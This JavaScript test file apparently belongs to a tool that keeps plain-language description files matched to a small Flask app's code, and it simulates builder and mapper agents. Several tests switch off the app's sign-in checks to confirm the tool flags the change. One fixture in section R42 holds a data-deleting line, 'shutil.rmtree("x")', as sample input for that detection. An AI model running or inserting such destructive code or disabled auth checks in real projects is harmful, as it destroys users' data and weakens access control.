  put(root, { '.kavana/failed.txt': 'still failing\n' });
  const stop = tool(root, 'next', '--failed');
  same('the third failure stops', stop.out.split('\n\nSENT BACK TO THE BUILDER')[0] + '\n', S("STOP: THE PROJECT'S OWN CHECKS STILL FAIL", 'still failing', 'The files as they were before the build are in .kavana/before-build/1/; nothing was put back.', '',
    'Tell the user. To give the builder two more tries, run:', NEXT(root, ' --retry'), ''));
  ok(tool(root, 'next').out === stop.out, 'and stays stopped');
  same('--retry: the builder again', tool(root, 'next', '--retry').out, WITH(root, true));
  ok(sentBuild(root).includes('still failing'), 'with what the checks printed');
  builder(root, ADD());
  // R49: a file edited while the checks run, then --ok: refused, and nothing noted
  edit(root, 'app/main.py', 'return "Name is required.", 400', 'return "Name is required.", 401');
  const late = tool(root, 'next', '--ok');
  ok(first(late.out) === 'STOP: THE CODE CHANGED AFTER THE BUILD. Nothing was written.' && late.out.includes('\napp/main.py') && late.out.includes(NEXT(root, ' --retry')) && !late.out.includes(' --ok'), '--ok after a change is refused ' + J(late.out + late.err));
  ok(state(root).update.tested === false, 'and nothing is noted');
  // --retry looks at it as at the work of the builder: the line stands in a place of what was built, so the checks again
  same('--retry: the checks again', tool(root, 'next', '--retry').out, CHECKS(root));
  edit(root, 'app/main.py', 'tools=tools)', 'tools=tools, n=1)');
  const outside = tool(root, 'next', '--retry');
  ok(first(outside.out) === 'STOP: THE CODE CHANGED AFTER THE BUILD, OUTSIDE THE PLACES OF THIS CHANGE' && outside.out.includes('these new lines are in no place of what was built'), 'a change elsewhere is not taken as the builder\'s ' + J(outside.out));
  edit(root, 'app/main.py', 'tools=tools, n=1)', 'tools=tools)');
  same('put back, the checks', tool(root, 'next', '--retry').out, CHECKS(root));
  const ok1 = tool(root, 'next', '--ok');
  ok(sheetNames(ok1.out).length === 1, '--ok: the check ' + J(ok1.out + ok1.err));
  const again = tool(root, 'next', '--ok');
  ok(again.code === 1 && again.err.includes('--ok answers a step'), '--ok a second time is refused ' + J(again.out + again.err));
  const done = passAll(root, ok1);
  ok(done.out.startsWith(HEAD_DONE) && done.out.includes('\nThe session reported that these commands passed: python -m pytest. The tool did not run them.\n'), 'DONE says what the session reported ' + J(done.out));
} catch (e) { crashed(e); }

section('T10: a clash that the Kavana files win');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  edit(root, 'kavana/site.kav', NAME_SAYS, 'refuse an empty name with a polite message');
  tool(root, 'next', '--source');
  const r = onward(root);
  ok(r.out === BUILD_STEP(root, 1) && orderOf(root).includes('\n    function:addTool/line:1        PLACE or NONE\n        human    refuse an empty name with a polite message\n') &&
    orderOf(root).includes('\n    line   ' + NAME_SAYS + '\n') && orderOf(root).includes('\n  ITS CODE   app/main.py:14-22\n'),
    'the builder has both the description and all its code, with the line that changed ' + J(r.out + orderOf(root)));
  const b = builder(root, ADD(), [['app/main.py', 'A name is required.', 'Please give a name.']]);
  ok(passAll(root, b).out.includes('\n  ~ function:addTool/line:1    app/main.py:14-18\n') && verified(root), 'built and recorded ' + J(b.out));
} catch (e) { crashed(e); }

section('T10: changes on the two sides at different places, in one run');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool WHERE id IS ?');
  const { out } = atBuild([TRIM], root);
  ok(out === BUILD_STEP(root, 1) && orderOf(root).includes('\nfunction:removeTool/line:1    app/main.py:25-30    remove the tool with this id, then show the list again    (its code changed after it was described: keep what the code does now)\n'), 'the builder is told of the change of the user ' + J(orderOf(root)));
  const r = builder(root, ADD(), [TRIMMED]);
  same('then the mapper, for the change of the user', r.out, UPDATE_STEP(root));
  same('its list', J(listsOf(root)), LISTS('CHANGED     function:removeTool/line:1    app/main.py:25-30        it says: remove the tool with this id, then show the list again'));
  const edited = codeOf(root);
  follow(root, { 'function:removeTool/line:1': ['app/main.py:25-30'] }, [['kavana/site.kav', 'remove the tool with this id, then show the list again', 'remove the tool that is this id, then show the list again']]);
  const done = finishUpdate(root);
  ok(done.out.startsWith(HEAD_DONE) && done.out.includes('\n  ~ function:addTool/line:2    app/main.py:19-22\n') && done.out.includes('\n  ~ function:removeTool/line:1    app/main.py:25-30\n') && codeOf(root) === edited && verified(root), 'DONE names both ' + J(done.out + done.err));
} catch (e) { crashed(e); }

section('T10: a failure of the check goes to the builder, another to the mapper');
try {
  const root = atDone();
  edit(root, 'app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool WHERE id IS ?');
  atBuild([TRIM], root);
  builder(root, ADD(), [TRIMMED]);
  follow(root, { 'function:removeTool/line:1': ['app/main.py:25-30'] });
  onward(root);
  // removeTool is what the user changed before the build, and no line of the builder stands near it
  checked(root, { update: 'function:addTool/line:2: the name is not trimmed of tabs\nfunction:removeTool/line:1: it does not show the list\n' });
  const next = tool(root, 'next');
  same('the builder for what was built', next.out, BUILD_STEP(root, 1, true));
  same('with its failure', J(sentBuild(root)), J(['The check read the code against the descriptions and found:', 'function:addTool/line:2: the name is not trimmed of tabs']));
  const m = builder(root, ADD(), [['app/main.py', '(name.strip(),))', '(name.strip(" \\t"),))']]);
  same('then the mapper for the other', m.out, UPDATE_STEP(root));
  ok(J(sent(root, 'update')) === J(['Give the whole answer again, with these put right:', 'function:removeTool/line:1: it does not show the list']), 'with its failure ' + J(sent(root, 'update')));
  follow(root, { 'function:removeTool/line:1': ['app/main.py:25-30'] });
  const done = finishUpdate(root);
  ok(done.out.startsWith(HEAD_DONE) && verified(root), 'and the run ends ' + J(done.out + done.err));

  // R51: a neighbour in a file that the builder changed goes back to the builder
  const near = atBuild([TRIM]).root;
  builder(near, ADD(), [TRIMMED]);
  checked(near, { update: 'function:removeTool/line:1: it does not show the list\n' });
  same('a neighbour in a file that was touched goes to the builder', tool(near, 'next').out, BUILD_STEP(near, 1, true));
} catch (e) { crashed(e); }

section('R45: a second round of the builder, after the mapper put a line before what it had touched');
try {
  const root = atDone();
  edit(root, 'app/main.py', '    db.execute("DELETE FROM tool WHERE id = ?", (id,))', '    if id < 1:\n        return "No such tool.", 404\n    db.execute("DELETE FROM tool WHERE id = ?", (id,))');
  edit(root, ...TRIM);
  same('the builder first', onward(root).out, BUILD_STEP(root, 1));
  const m = builder(root, ADD('ALSO function:removeTool/line:1: app/main.py:25-32: a tool is found by IS'), [TRIMMED, ['app/main.py', 'WHERE id = ?", (id,))', 'WHERE id IS ?", (id,))']]);
  same('then the mapper for the code that the user changed', m.out, UPDATE_STEP(root));
  const REMOVE = { 'function:removeTool/line:1': ['app/main.py:27-28'], 'function:removeTool/line:2': ['app/main.py:25-26', 'app/main.py:29-32'] };
  follow(root, REMOVE, [['kavana/site.kav', '    {\n        human:  "remove the tool with this id', '    {\n        human:  "refuse an id under 1",\n        intent: "Say what the code does.",\n        agent:  ""\n    }\n    {\n        human:  "remove the tool with this id']]);
  let r = onward(root);
  ok(sheetNames(r.out).length === 1, 'the check ' + J(r.out + r.err));
  checked(root, { update: 'function:removeTool/line:2: it does not show the list\n' });
  r = tool(root, 'next');
  same('its failure goes to the builder, at the address of now', r.out, BUILD_STEP(root, 1, true));
  ok(J(sentBuild(root).slice(1)) === J(['function:removeTool/line:2: it does not show the list']) && orderOf(root).includes('\nfunction:removeTool/line:2    '),
    'with the description and its lines ' + J(orderOf(root)));
  const after = builder(root, ADD(), [['app/main.py', '(name.strip(),))', '(name.strip(" \\t"),))']]);
  same('after it, the mapper for the code that the user changed', after.out, UPDATE_STEP(root));
  ok(listsOf(root).some((x) => x.startsWith('CHANGED     function:removeTool/line:2 ')), 'told of at the address of now ' + J(requestOf(root)));
  follow(root, REMOVE);
  const d = finishUpdate(root);
  ok(d.out.startsWith(HEAD_DONE) && d.out.includes('function:removeTool/line:2: a tool is found by IS') && verified(root), 'and the run ends ' + J(d.out + d.err));
} catch (e) { crashed(e); }

// ---------------------------------------------------------------- 10.10a: the app with twins: two routes with the same check
const CHECK = S('    if not session.get("user"):', '        return "Sign in first.", 403', '');
const TWIN = S('from flask import Flask, redirect, request, session', '', 'from db import get_db', '', 'app = Flask(__name__)', '', '',
  '@app.route("/add", methods=["POST"])', 'def add():', CHECK.trimEnd(), '    name = request.form["name"]', '    db = get_db()', '    db.execute("INSERT INTO tool (name) VALUES (?)", (name,))', '    db.commit()', '    return redirect("/")', '', '',
  '@app.route("/<int:id>/remove", methods=["POST"])', 'def remove(id):', CHECK.trimEnd(), '    db = get_db()', '    db.execute("DELETE FROM tool WHERE id = ?", (id,))', '    db.commit()', '    return redirect("/")', '');
const ADD_SAYS = 'only a signed-in user may add a tool, else say Sign in first.', REMOVE_SAYS = 'only a signed-in user may remove a tool, else say Sign in first.';
const SITE_TWIN = SITE_DONE.replace('refuse an empty name with the message Name is required', ADD_SAYS).replace('    "remove the tool with this id', '    "' + REMOVE_SAYS + '"\n    "remove the tool with this id');
const TWIN_ANSWER = {
  clauses: {
    'page:ToolsPage/webpart:1': ['app/templates/index.html:9-15'], 'page:ToolsPage/webpart:2': ['app/templates/index.html:5-8'],
    'function:addTool/line:1': ['app/main.py:10-11'], 'function:addTool/line:2': ['app/main.py:8-9', 'app/main.py:12-16'],
    'function:removeTool/line:1': ['app/main.py:21-22'], 'function:removeTool/line:2': ['app/main.py:19-20', 'app/main.py:23-26']
  },
  left: [{ at: 'app/main.py:1-5', why: 'setup', says: 'Imports and the app.' }, { at: 'app/templates/index.html:1-4', why: 'plumbing', says: 'The head of the page.' }],
  gaps: []
};
// a done mapping of the app with twins
function atTwin() { const root = atMap({ 'app/main.py': TWIN }); pages(root, TWIN_ANSWER, SITE_TWIN); store(root); tool(root, 'next'); toDone(root); return root; }
const listed1 = (root) => listsOf(root).slice(1, -1).join('\n');
const askedOn = (root) => { const s = sheet(root, 'update'); return s.slice(s.indexOf('## ANSWER QUESTION 1'), s.indexOf('## ALREADY CHECKED')); };
// The made-up agents go on: a check that answers truly fails what is said, and the mapper answers as it did. Returns the end.
const untold = (root) => sent(root, 'update').filter((x) => /^ {2}\S+:\d+-\d+$/.test(x)).map((x) => ({ at: x.trim(), why: 'not-in-kavana', says: 'Another way.' }));
// a run that the check does not pass ends all the same: its first line says so, and it names each open line
const SAID_OPEN = (end, line) => /^DONE: RECORDED, AND THE CHECK STILL DISAGREES\. Do not say that the Kavana files follow the code/.test(end) && end.includes('\nTHE CHECK DISAGREES (') && end.includes('\n  ' + line + '\n');
function insist(root, failure, clauses, out, left = [], sheets = []) {
  for (let i = 0; i < 12 && !/^(STOP|DONE)/.test(out); i++) {
    if (sheetNames(out).length) { sheets.push(sheet(root, 'update')); checked(root, { update: failure + '\n' }); }
    else if (out.startsWith(FOLLOWING)) follow(root, clauses, [], left.concat(untold(root)));
    else if (out.startsWith('STEP: REVIEW')) reviewAnswer(root);
    out = tool(root, 'next').out;
  }
  return out;
}

section('10.10a: the app with twins, mapped');
try {
  const root = atTwin();
  ok(verified(root) && mapOf(root).clauses['function:removeTool/line:1'].places.length === 1, 'the app with twins is mapped ' + J(mapOf(root).clauses));
} catch (e) { crashed(e); }

section('R40: the check of one route of two: the other one keeps its own');
try {
  const FAIL = 'function:addTool/line:1: it says only a signed-in user may add, and nothing on this way asks for sign-in';
  for (const [what, change] of [
    ['taken out', (x) => x.replace(CHECK + '    name', '    name')],
    ['moved below its return', (x) => x.replace(CHECK + '    name', '    name').replace('    return redirect("/")\n\n\n@app.route("/<int:id>', '    return redirect("/")\n' + CHECK + '\n\n@app.route("/<int:id>')],
    ['moved to the top of the other route', (x) => x.replace(CHECK + '    name', '    name').replace('def remove(id):\n', 'def remove(id):\n' + CHECK)]]) {
    const root = atTwin();
    put(root, { 'app/main.py': change(TWIN) });
    const r = tool(root, 'next');
    const lists = listed1(root);
    ok(r.out === UPDATE_STEP(root) && /(CHANGED|LOST) +function:addTool\/line:1 /.test(lists) && !lists.includes('function:removeTool/line:1'), 'the check ' + what + ': the first is told of, the second not ' + J(lists || r.out));
    // the mapper keeps the description, at a line of the route: it is asked, and there is no DONE
    const at = read(root, 'app/main.py').split('\n').findIndex((x) => x.includes('name = request.form')) + 1;
    // the lines that are new, it leaves out
    const more = listsOf(root).filter((x) => x.startsWith('NEW CODE ')).map((x) => ({ at: x.slice(12).trim(), why: 'not-in-kavana', says: 'The check, moved.' }));
    follow(root, { 'function:addTool/line:1': ['app/main.py:' + at] }, [], more);
    const next = onward(root);
    ok(askedOn(root).includes('\nfunction:addTool/line:1    app/main.py:' + at + '-' + at + '\n'), 'and it is asked ' + J(askedOn(root)));
    const end = insist(root, FAIL, { 'function:addTool/line:1': ['app/main.py:' + at] }, next.out, more);
    ok(SAID_OPEN(end, FAIL), 'and it cannot end with the two said to agree ' + J(end));
  }
  const RENAME = S('@app.route("/rename", methods=["POST"])', 'def rename():', CHECK.trimEnd(), '    db = get_db()', '    db.execute("UPDATE tool SET name = ?", (request.form["name"],))', '    db.commit()', '    return redirect("/")', '', '', '');
  for (const [where, change] of [['before', (x) => x.replace('@app.route("/add"', RENAME + '@app.route("/add"')], ['between', (x) => x.replace('@app.route("/<int', RENAME + '@app.route("/<int')], ['after', (x) => x + '\n\n' + RENAME.trimEnd() + '\n']]) {
    const root = atTwin();
    put(root, { 'app/main.py': change(TWIN) });
    tool(root, 'next');
    const lists = listsOf(root).slice(1, -1);
    ok(lists.length && lists.every((x) => x.startsWith('NEW CODE ')), 'a third route ' + where + ' them: only new code ' + J(lists));
  }
} catch (e) { crashed(e); }

section('R41: a changed file is checked whole');
try {
  const root = atTwin();
  edit(root, 'app/main.py', 'def add():\n', 'def add():\n    return redirect("/")\n');
  tool(root, 'next');
  const back = [{ at: 'app/main.py:10-10', why: 'dead', says: 'A way back.' }];
  follow(root, {}, [], back);
  const r = onward(root);
  ok(askedOn(root).includes('\nfunction:addTool/line:1    app/main.py:11-12\n'), 'a return put above a check: the check is asked again ' + J(askedOn(root) + r.out));
  const end = insist(root, 'function:addTool/line:1: the return above it means that the check is never reached', {}, r.out, back);
  ok(SAID_OPEN(end, 'function:addTool/line:1: the return above it means that the check is never reached'), 'and with a failure DONE says that the check disagrees ' + J(end));

  const left = atTwin();
  edit(left, 'app/main.py', 'app = Flask(__name__)\n', '');
  const c = onward(left);
  ok(sheetNames(c.out).length === 1 && askedOn(left).includes('\nfunction:addTool/line:1    ') && askedOn(left).includes('\nfunction:removeTool/line:1    ') && !askedOn(left).includes('page:ToolsPage/webpart:2'),
    'a line of left taken out: all that is described in the file is asked ' + J(c.out + (sheetNames(c.out).length ? askedOn(left) : '')));
  const no = insist(left, 'function:removeTool/line:1: the app is gone, and nothing is asked of anybody', {}, c.out);
  ok(SAID_OPEN(no, 'function:removeTool/line:1: the app is gone, and nothing is asked of anybody'), 'and with a failure DONE says that the check disagrees ' + J(no));
} catch (e) { crashed(e); }

section('10.10a: more ways to switch a check off');
try {
  const FAIL = 'function:addTool/line:1: it says only a signed-in user may add, and nothing on this way asks for sign-in';
  const asks = (sheets, ad) => sheets.some((s) => s.slice(s.indexOf('## ANSWER QUESTION 1'), s.indexOf('## ALREADY CHECKED')).includes('\n' + ad + '    '));
  for (const [what, change] of [
    ['commented out', (x) => x.replace(CHECK + '    name', '    # if not session.get("user"):\n    #     return "Sign in first.", 403\n    name')],
    ['behind a switch', (x) => x.replace(CHECK + '    name', '    if app.debug:\n        if not session.get("user"):\n            return "Sign in first.", 403\n    name')],
    ['moved into a function that nobody calls', (x) => x.replace(CHECK + '    name', '    name').replace('@app.route("/add"', 'def unused():\n' + CHECK + '\n\n@app.route("/add"')]]) {
    const root = atTwin(), sheets = [];
    put(root, { 'app/main.py': change(TWIN) });
    const out = tool(root, 'next').out;
    const at = read(root, 'app/main.py').split('\n').findIndex((x) => x.includes('name = request.form')) + 1, claim = { 'function:addTool/line:1': ['app/main.py:' + at] };
    const more = out.startsWith(FOLLOWING) ? listsOf(root).filter((x) => x.startsWith('NEW CODE ')).map((x) => ({ at: x.slice(12).trim(), why: 'not-in-kavana', says: 'Another way.' })) : [];
    const end = insist(root, FAIL, claim, out, more, sheets);
    ok(asks(sheets, 'function:addTool/line:1') && SAID_OPEN(end, FAIL), 'the check ' + what + ': asked again, and DONE says that the check disagrees ' + J(end));
  }
  // a sign-in of a decorator, in the place of the address or among the lines that are left out
  const APP_LOGIN = APP['app/main.py'].replace('@app.route("/")\n', '@app.route("/")\n@login_required\n'), CLOSED = SITE_DONE.replace('    page ToolsPage', '    @auth\n    page ToolsPage');
  for (const [where, route, left] of [['in the place of the address', ['app/main.py:8-9'], []], ['among the lines that are left out', ['app/main.py:8'], [{ at: 'app/main.py:9', why: 'plumbing', says: 'A decorator.' }]]]) {
    const login = atMap({ 'app/main.py': APP_LOGIN }), sheets = [];
    pages(login, changed(PAGES_ANSWER, (a) => { Object.assign(a.clauses, { 'page:ToolsPage/route': route, 'page:ToolsPage/webpart:1': ['app/main.py:10-12', 'app/templates/index.html:9-15'],
      'function:addTool/line:1': ['app/main.py:15-19'], 'function:addTool/line:2': ['app/main.py:20-23'], 'function:removeTool/line:1': ['app/main.py:26-31'] }); a.left.push(...left); }), CLOSED);
    store(login);
    tool(login, 'next');
    toDone(login);
    edit(login, 'app/main.py', '@login_required\n', '');
    const end = insist(login, 'page:ToolsPage/route: it says signed-in visitors, and nothing asks for sign-in', { 'page:ToolsPage/route': ['app/main.py:8'] }, tool(login, 'next').out, [], sheets);
    ok(asks(sheets, 'page:ToolsPage/route') && SAID_OPEN(end, 'page:ToolsPage/route: it says signed-in visitors, and nothing asks for sign-in'), 'a decorator ' + where + ' taken out, @auth kept: asked, and DONE says that the check disagrees ' + J(end));
  }
} catch (e) { crashed(e); }

section('R42: what is no clean import is new code');
try {
  const root = atTwin();
  edit(root, 'app/main.py', 'from db import get_db\n', 'from db import get_db\nimport shutil; shutil.rmtree("x")\n');
  put(root, { 'app/jobs.js': 'const a = require("./a");\nrequire("./jobs").start({\n  every: 5\n});\nimport "./patch";\n', 'app/calls.py': 'from a import (b,\n    c())\n' });
  const r = tool(root, 'next');
  same('each of them', J([r.out === UPDATE_STEP(root), listed1(root).split('\n')]), J([true, ['NEW CODE    app/calls.py:1-2', 'NEW CODE    app/jobs.js:2-5', 'NEW CODE    app/main.py:4-8']]));
  const clean = atTwin();
  edit(clean, 'app/main.py', 'from db import get_db\n', 'from db import get_db\nimport os  # the system\nfrom x import (a,\n    b,  # two\n)\n');
  put(clean, { 'app/clean.js': 'import x from "x";\nconst y = require("y");\nconst {a, b} = require("z");\n' });
  const c = tool(clean, 'next');
  ok(first(c.out) === 'DONE: THE KAVANA FILES FOLLOW THE CODE AGAIN. No file of the code was changed.' && verified(clean), 'clean imports need no agent ' + J(c.out + c.err));
} catch (e) { crashed(e); }

section('R43: every edit of the mapper is seen');
try {
  const EDITS = [['kavana/site.kav', 'at "/" {', 'at "/tools" {'], ['kavana/site.kav', '    page ToolsPage', '    @auth\n    page ToolsPage'],
    ['kavana/store.kav', 'name: text', 'name: number'], ['kavana/store.kav', '"The name of the tool."', '"What the tool is called."']];
  const root = atDone();
  edit(root, 'app/main.py', 'Name is required.', 'A name is required.');
  tool(root, 'next');
  const PLACE = { 'function:addTool/line:1': ['app/main.py:14-18'] };
  follow(root, PLACE, [['kavana/site.kav', 'the message Name is required', 'the message A name is required'], ...EDITS]);
  tool(root, 'next');
  same('an address, @auth, a type and the text of a column, without cause: sent back', J(sent(root, 'update').slice(sent(root, 'update').indexOf('descriptions that changed although their code did not:'))),
    J(['descriptions that changed although their code did not:', '  page:ToolsPage/route: its code did not change, and its description did: put it back, or give the reason in `also`',
      '  table:Tools/column:name: its code did not change, and its description did: put it back, or give the reason in `also`']));
  follow(root, { ...PLACE, 'table:Tools/column:name': ['app/schema.sql:3-6'] }, [], [], [{ at: 'page:ToolsPage/route', says: 'the page is for signed-in visitors, at /tools' }, { at: 'table:Tools/column:name', says: 'the column holds a number' }]);
  const r = onward(root);
  ok(sheetNames(r.out).length === 1 && askedOn(root).includes('\npage:ToolsPage/route    ') && askedOn(root).includes('\ntable:Tools/column:name    '), 'with the reasons, they are on the sheet ' + J(r.out + askedOn(root)));
  const done = finishUpdate(root);
  ok(['\n  ~ page:ToolsPage/route\n', '\n      why  the page is for signed-in visitors, at /tools\n  ~ page:ToolsPage   who may use it: was everyone, now signed-in visitors\n', '\n  ~ table:Tools/column:name    app/schema.sql:3-6\n', '\n      why  the column holds a number\n']
    .every((x) => done.out.includes(x)) && verified(root), 'and printed, each with its reason ' + J(done.out + done.err));

  const APP_LOGIN = APP['app/main.py'].replace('@app.route("/")\n', '@app.route("/")\n@login_required\n');
  const CLOSED = SITE_DONE.replace('    page ToolsPage', '    @auth\n    page ToolsPage');
  const login = atMap({ 'app/main.py': APP_LOGIN });
  pages(login, changed(PAGES_ANSWER, (a) => { Object.assign(a.clauses, { 'page:ToolsPage/route': ['app/main.py:8-9'], 'page:ToolsPage/webpart:1': ['app/main.py:10-12', 'app/templates/index.html:9-15'],
    'function:addTool/line:1': ['app/main.py:15-19'], 'function:addTool/line:2': ['app/main.py:20-23'], 'function:removeTool/line:1': ['app/main.py:26-31'] }); }), CLOSED);
  store(login);
  tool(login, 'next');
  toDone(login);
  edit(login, 'app/main.py', '@login_required\n', '');
  tool(login, 'next');
  follow(login, { 'page:ToolsPage/route': ['app/main.py:8'] }, [['kavana/site.kav', '    @auth\n', '']]);
  const open = finishUpdate(login);
  ok(open.out.includes('\n  ~ page:ToolsPage   who may use it: was signed-in visitors, now everyone\n') && verified(login), 'a decorator taken out, and @auth with it: printed ' + J(open.out + open.err));
} catch (e) { crashed(e); }

section('R44: what is gone goes');
try {
  const REMOVE_ROUTE = TWIN.slice(TWIN.indexOf('@app.route("/<int:id>/remove"'));
  const root = atDone(), remove = APP['app/main.py'].slice(APP['app/main.py'].indexOf('@app.route("/<int:id>/remove"'));
  edit(root, 'app/main.py', remove, '');
  tool(root, 'next');
  follow(root, {});
  tool(root, 'next');
  ok(sent(root, 'update').includes('function:removeTool: its code is gone, and it is still described'), 'kept: sent back ' + J(sent(root, 'update')));
  put(root, { 'kavana/site.kav': read(root, 'kavana/site.kav').replace(/function removeTool\(id: number\) \{\n +\{[^}]*\}\n\}\n/, '') });
  follow(root, {});
  const out = finishUpdate(root);
  ok(out.out.startsWith('DONE') && /\n {2}- function:removeTool/.test(out.out) && !read(root, 'kavana/site.kav').includes('removeTool') && verified(root), 'taken out: DONE, and it is in WHAT CHANGED ' + J(out.out + out.err));

  const twin = atTwin();
  edit(twin, 'app/main.py', '\n\n' + REMOVE_ROUTE, '');
  tool(twin, 'next');
  ok(listed1(twin).startsWith('GONE        function:removeTool: '), 'the unit is marked GONE ' + J(listsOf(twin)));
  follow(twin, { 'function:removeTool/line:1': ['app/main.py:10-11'], 'function:removeTool/line:2': ['app/main.py:12-16'] });
  const r = onward(twin);
  ok(sheetNames(r.out).length === 1 && askedOn(twin).includes('\nfunction:removeTool/line:1    app/main.py:10-11\n'), 'kept with a place on the twin: the sheet asks it ' + J(r.out + askedOn(twin)));
  const done = finishUpdate(twin);
  ok(done.out.includes('\n  ~ function:removeTool   its code was gone, and it is described at app/main.py:10-11, app/main.py:12-16\n') && verified(twin), 'and it is in WHAT CHANGED ' + J(done.out + done.err));
} catch (e) { crashed(e); }

section('R45: was and now are told of the same description');
try {
  const root = atDone();
  edit(root, 'app/main.py', '    if not name:\n        return "Name is required.", 400', '    name = name.strip()\n    if not name:\n        return "A name is required.", 400');
  tool(root, 'next');
  follow(root, { 'function:addTool/line:1': ['app/main.py:17'], 'function:addTool/line:2': ['app/main.py:14-16', 'app/main.py:18-19'] },
    [['kavana/site.kav', '    {\n        human:  "refuse an empty name with the message Name is required"', '    "take the spaces off the name"\n    {\n        human:  "refuse an empty name with the message A name is required"']]);
  const done = finishUpdate(root);
  ok(done.out.includes('\n  + function:addTool/line:1    app/main.py:17-17\n      now  take the spaces off the name\n  ~ function:addTool/line:2    app/main.py:14-16, app/main.py:18-19\n      was  refuse an empty name with the message Name is required\n      now  refuse an empty name with the message A name is required\n') && verified(root),
    'a line put in before a changed one: + for the new, ~ with the right was for the other ' + J(done.out + done.err));
} catch (e) { crashed(e); }

section('R46: a clash holds for the whole unit');
try {
  const WHEN = 'when "the remove button is pressed" => removeTool(0)';
  const SITE_WHEN = SITE_DONE.replace('each with a button that removes it")\n', 'each with a button that removes it")\n        ' + WHEN + '\n');
  const whenDone = () => {
    const root = atMap();
    pages(root, changed(PAGES_ANSWER, (a) => { a.clauses['page:ToolsPage/when:removeTool'] = ['app/templates/index.html:12']; }), SITE_WHEN);
    store(root);
    tool(root, 'next');
    toDone(root);
    put(root, { 'kavana/site.kav': read(root, 'kavana/site.kav').replace(/ +when \{[^}]*\} => removeTool\(0\)\n/, '').replace(/function removeTool\(id: number\) \{\n +\{[^}]*\}\n\}\n/, '') });
    if (read(root, 'kavana/site.kav').includes('removeTool')) throw new Error('removeTool is still named');
    edit(root, 'app/main.py', 'DELETE FROM tool WHERE id = ?', 'DELETE FROM tool WHERE id IS ?');
    return root;
  };
  const root = whenDone(), was = snapshot(root), stop = tool(root, 'next');
  same('one entry for each unit, with every line of it', stop.out, S(BOTH,
    'function:removeTool    (taken out)    app/main.py:25-30', '    signature    was:  removeTool(id: number)', '    line:1    was:  remove the tool with this id, then show the list again', '    and what names it: page:ToolsPage/when:removeTool',
    'page:ToolsPage    kavana/site.kav, line 3', '    when:removeTool    was:  when "the remove button is pressed" => removeTool(0)        now:  (taken out)',
    ...KEEP_BOTH(root), ''));
  ok(snapshot(root) === was, 'and no byte changed');
  same('--code: to the mapper', tool(root, 'next', '--code').out, UPDATE_STEP(root));
  ok(requestOf(root).includes('\nAGAIN       function:removeTool: '), 'which is told to describe it again ' + J(listsOf(root)));
  follow(root, { 'function:removeTool/line:1': ['app/main.py:25-30'], 'page:ToolsPage/when:removeTool': ['app/templates/index.html:12'] },
    [['kavana/site.kav', '        webpart({\n            human:  "a form', '        ' + WHEN + '\n        webpart({\n            human:  "a form'], ['kavana/site.kav', 'function addTool', 'function removeTool(id: number) {\n    "remove the tool with this id, then show the list again"\n}\nfunction addTool']]);
  const done = finishUpdate(root);
  ok(first(done.out) === 'DONE: THE KAVANA FILES FOLLOW THE CODE AGAIN. No file of the code was changed.' && read(root, 'kavana/site.kav').includes('function removeTool') && verified(root), 'and ends in DONE with the function back ' + J(done.out + done.err));
  ok(first(tool(root, 'next').out) === 'DONE: NOTHING CHANGED SINCE THE MAPPING', 'and the same STOP does not come again');

  const src = whenDone();
  const b = onward(src, tool(src, 'next', '--source'));
  ok(first(b.out).startsWith('STEP: BUILD') && orderOf(src).includes('\n- function:removeTool\n') && orderOf(src).includes('\n~ page:ToolsPage\n') && orderOf(src).includes('\n    when   when "the remove button is pressed" => removeTool(0)\n'), '--source: to the builder ' + J(b.out + orderOf(src)));
} catch (e) { crashed(e); }

section('R40: a mapping with no lines gets them when nothing changed');
try {
  const root = atDone(), map = mapOf(root);
  for (const f of Object.values(map.files)) { delete f.lines; delete f.imports; }
  for (const c of Object.values(map.clauses)) for (const p of c.places || []) delete p.from;
  for (const x of map.left) delete x.from;
  put(root, { 'kavana/kavana-map.json': JSON.stringify(map, null, 1) });
  const r = tool(root, 'next'), now = mapOf(root);
  ok(first(r.out) === 'DONE: NOTHING CHANGED SINCE THE MAPPING' && Object.values(now.files).every((f) => f.lines !== undefined) && now.clauses['function:addTool/line:1'].places[0].from === 14 && verified(root),
    'written, with no other word ' + J(r.out + r.err));
  const bytes = read(root, 'kavana/kavana-map.json');
  tool(root, 'next');
  ok(read(root, 'kavana/kavana-map.json') === bytes, 'and only once');
} catch (e) { crashed(e); }

// ---------------------------------------------------------------- R47, and 10.10b: road a by units
section('R47: what is not read is named in DONE, verify and places');
try {
  const root = atDone({ 'data.csv': 'x\n', 'deploy/config.yml': 'a: 1\n', 'logo.png': 'x', 'package-lock.json': '{}' });
  const list = 'NOT READ (2)\n  .csv 1: data.csv\n  .yml 1: deploy/config.yml\n';
  const r = tool(root, 'next');
  ok(first(r.out) === 'DONE: NOTHING CHANGED SINCE THE MAPPING' && r.out.includes(list + 'Nothing in the Kavana files tells of these. If one of them holds what a visitor can notice, tell the user.\nTo have a kind or a file read, name it in "read" in kavana.json.\n'), 'DONE names them ' + J(r.out));
  const v = tool(root, 'verify');
  ok(v.code === 0 && v.out.includes(list) && v.out.endsWith('\nthe mapping is complete for the files that were read\n') && !v.out.includes('logo.png') && !v.out.includes('package-lock'), 'verify too, and passes ' + J(v.out));
  put(root, { '.kavana/answer.json': J({ clauses: {}, left: [], gaps: [] }) });
  ok(tool(root, 'places', path.join(root, '.kavana/answer.json')).out.includes(list), 'and places');
  fs.rmSync(path.join(root, '.kavana/places.json'));
  put(root, { 'kavana.json': J({ ...JSON.parse(read(root, 'kavana.json')), leave: ['tests', 'deploy'] }) });
  ok(tool(root, 'verify').out.includes('NOT READ (1)\n  .csv 1: data.csv\n'), '"leave" takes a file off the list');
  const views = ['views/a.erb', 'views/b.ejs', 'views/c.hbs', 'views/d.twig'];
  put(root, Object.fromEntries(views.map((v) => [v, '<form action="/a" method="post"></form>\n'])));
  put(root, { '.kavana/answer.json': J({ clauses: {}, left: views.map((v) => ({ at: v, why: 'setup', says: 'x' })), gaps: [] }) });
  const p = tool(root, 'places', path.join(root, '.kavana/answer.json')).out;
  const setup = p.slice(p.indexOf('ways in and out that were left out as setup:'), p.indexOf('ways in and out that were left out as plumbing:'));
  ok(views.every((v) => setup.includes(v)), 'a form in erb, ejs, hbs and twig is found, and is not setup ' + J(p));
} catch (e) { crashed(e); }

section('what a role says, and a change of the agent line alone');
try {
  const root = atDone();
  edit(root, 'kavana/site.kav', 'function addTool', 'role Keeper "The one who keeps the shed."\nfunction addTool');
